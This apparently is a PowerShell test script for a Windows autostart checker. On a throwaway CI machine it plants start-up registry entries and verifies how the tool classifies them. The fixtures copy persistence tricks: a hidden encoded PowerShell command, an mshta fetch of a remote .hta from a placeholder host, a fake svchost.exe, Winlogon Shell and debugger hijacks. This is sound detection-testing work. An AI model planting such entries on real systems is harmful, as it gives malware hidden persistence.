# Only for a throwaway test machine: plants harmless start entries, runs the check, and looks for the right answers.
if ($env:GITHUB_ACTIONS -ne 'true' -or $env:RUNNER_ENVIRONMENT -ne 'github-hosted') { 'This plants start entries. It runs only on a throwaway test machine.'; exit 2 }
$run = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
if (-not (Test-Path $run)) { New-Item $run -Force | Out-Null }
$notepad = "$env:SystemRoot\System32\notepad.exe"
New-Item -ItemType Directory -Force 'C:\Users\Public\helper' | Out-Null
Copy-Item $notepad 'C:\Users\Public\helper\svchost.exe'
$plants = [ordered]@{
    'Planted ordinary'  = @('fine', "`"$notepad`"")
    'Planted scrambled' = @('LOOK', 'powershell.exe -w hidden -enc ZQB4AGkAdAAgADAA')
    'Planted fetcher'   = @('LOOK', 'mshta.exe https://example.test/a.hta')
    'Planted disguise'  = @('LOOK', 'C:\Users\Public\helper\svchost.exe')
    'Planted AnyDesk'   = @('ASK', "`"$notepad`" --with AnyDesk")
    'Planted leftover'  = @('ASK', '"C:\Program Files\Gone App\gone.exe"')
}
foreach ($n in $plants.Keys) { Set-ItemProperty $run $n $plants[$n][1] }
# Four quieter places. The help buttons of the sign-in screen are tried only in pretend_windows.ps1, without writing anything.
$nt = 'Software\Microsoft\Windows NT\CurrentVersion'
$quiet = [ordered]@{
    'planted-shell'  = @('LOOK', "HKCU:\$nt\Winlogon", 'Shell', 'explorer.exe, planted-shell.exe')
    'planted-script' = @('LOOK', 'HKCU:\Environment', 'UserInitMprLogonScript', 'planted-script.cmd')
    'planted-load'   = @('ASK', "HKCU:\$nt\Windows", 'Load', 'planted-load.exe')
    'planted-swap'   = @('ASK', "HKLM:\$nt\Image File Execution Options\planted-target.exe", 'Debugger', 'planted-swap.exe')
}
foreach ($q in $quiet.Values) { if (-not (Test-Path $q[1])) { New-Item $q[1] -Force | Out-Null }; Set-ItemProperty $q[1] $q[2] $q[3] }
$out = powershell -NoProfile -ExecutionPolicy Bypass -File "$PSScriptRoot\..\windows.ps1" -All *>&1 | Out-String
$out
$bad = 0; $part = ''
$where = @{}
foreach ($line in $out -split "`r?`n") {
    if ($line -match '^LOOK FIRST') { $part = 'LOOK' } elseif ($line -match '^DO YOU KNOW') { $part = 'ASK' } elseif ($line -match '^FINE') { $part = 'fine' }
    if ($line -match '^  - (Planted \w+)') { $where[$Matches[1]] = $part }
    if ($line -match '(planted-(shell|script|load|swap))\.') { $where[$Matches[1]] = $part }
}
foreach ($n in $plants.Keys) { $ok = $where[$n] -eq $plants[$n][0]; if (-not $ok) { $bad++ }; "$(if ($ok) { 'ok  ' } else { 'MISS' }) $n wanted $($plants[$n][0]), got $($where[$n])" }
foreach ($n in $quiet.Keys) { $ok = $where[$n] -eq $quiet[$n][0]; if (-not $ok) { $bad++ }; "$(if ($ok) { 'ok  ' } else { 'MISS' }) $n wanted $($quiet[$n][0]), got $($where[$n])" }
exit $bad
